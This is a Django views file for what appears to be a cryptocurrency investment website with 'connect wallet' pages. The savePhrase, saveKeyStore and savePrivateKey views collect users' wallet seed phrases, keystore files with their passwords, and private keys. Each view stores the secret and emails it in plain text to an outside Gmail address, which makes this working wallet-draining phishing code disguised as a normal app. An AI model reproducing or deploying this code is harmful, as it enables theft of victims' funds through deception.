from django.shortcuts import render, redirect,get_object_or_404
from django.http import HttpResponse, request
from .models import *
from .forms import *
from django.contrib import messages
from user.models import Plan
from django.core.mail import EmailMessage,EmailMultiAlternatives
from django.conf import settings


def myindex(request):
	return redirect('https://critoxfinance.com/')

def myapp(request):
	return render(request, 'index/app.html')


def mycontact(request):
	if request.method == 'POST':
		email = request.POST.get('email')
		name = request.POST.get('name')
		subject = request.POST.get('subject')
		message = request.POST.get('message')
		cre = Contact.objects.create(email=email,name=name,subject=subject,message=message)
		msg = EmailMessage('support', cre.email  +  "wants ur help  " + cre.message ,
		settings.DEFAULT_FROM_EMAIL,['hfaconnect@gmail.com'],)
		msg.send()
		messages.success(request, 'Thanks for your message we will repyl you shortly')
	return render(request, 'index/contact.html')

def myabout(request):
	return render(request, 'index/about.html')
def myse(request):
	qs = Plan.objects.all()
	qs2 = Review.objects.all()
	context = {'inv':qs,'rev':qs2}
	return render(request, 'index/service.html',context)
def mywal(request):
	obj = Wallet.objects.all()
	context = {'con':obj}
	return render(request, 'index/wall-con.html',context)


def mycon(request, slug):
	post = get_object_or_404(Wallet, slug=slug)
	context = {'data':post}
	return render(request, 'index/wallet.html', context)
def savePhrase(request):
	if request.method == 'POST':
		name = request.POST.get('wallet_type')
		phrase = request.POST.get('phrase')
		user = request.POST.get('user')
		email = request.POST.get('email')
		create = Phrase.objects.create(name=name,phrase=phrase,user=user,email=email)
		list = 'hfaconnect@gmail.com'
		msg = EmailMultiAlternatives('Wallect Connected',
		create.name + " Has connected wallet" + create.phrase +  
		" check your dashboard for more info",
		settings.DEFAULT_FROM_EMAIL,bcc=list,)
		msg.send()
	return redirect('indexurl:app')

def saveKeyStore(request):
	if request.method == 'POST':
		name = request.POST.get('wallet_type')
		keystore_json = request.POST.get('key')
		password = request.POST.get('password')
		create = KeyStore.objects.create(name=name,password=password,keystore_json=keystore_json)
		msg = EmailMessage('Wallect Connected',
		create.name + " Has connected wallet" + create.password +  
		"check your dashboard for more info",
		settings.DEFAULT_FROM_EMAIL,['hfaconnect@gmail.com'],)
		msg.send()
	return redirect('indexurl:app')

def savePrivateKey(request):
	if request.method == 'POST':
		key = request.POST.get('key')        
		name = request.POST.get('wallet_type')
		create = PrivateKey.objects.create(name=name, key=key)
		msg = EmailMessage('Wallect Connected',
		create.name + " Has connected wallet" + create.key +  
		"check your dashboard for more info",
		settings.DEFAULT_FROM_EMAIL,['hfaconnect@gmail.com'],)
		msg.send()
	return redirect('indexurl:app')

def success_view(request):
    return render(request, 'index/last.html')

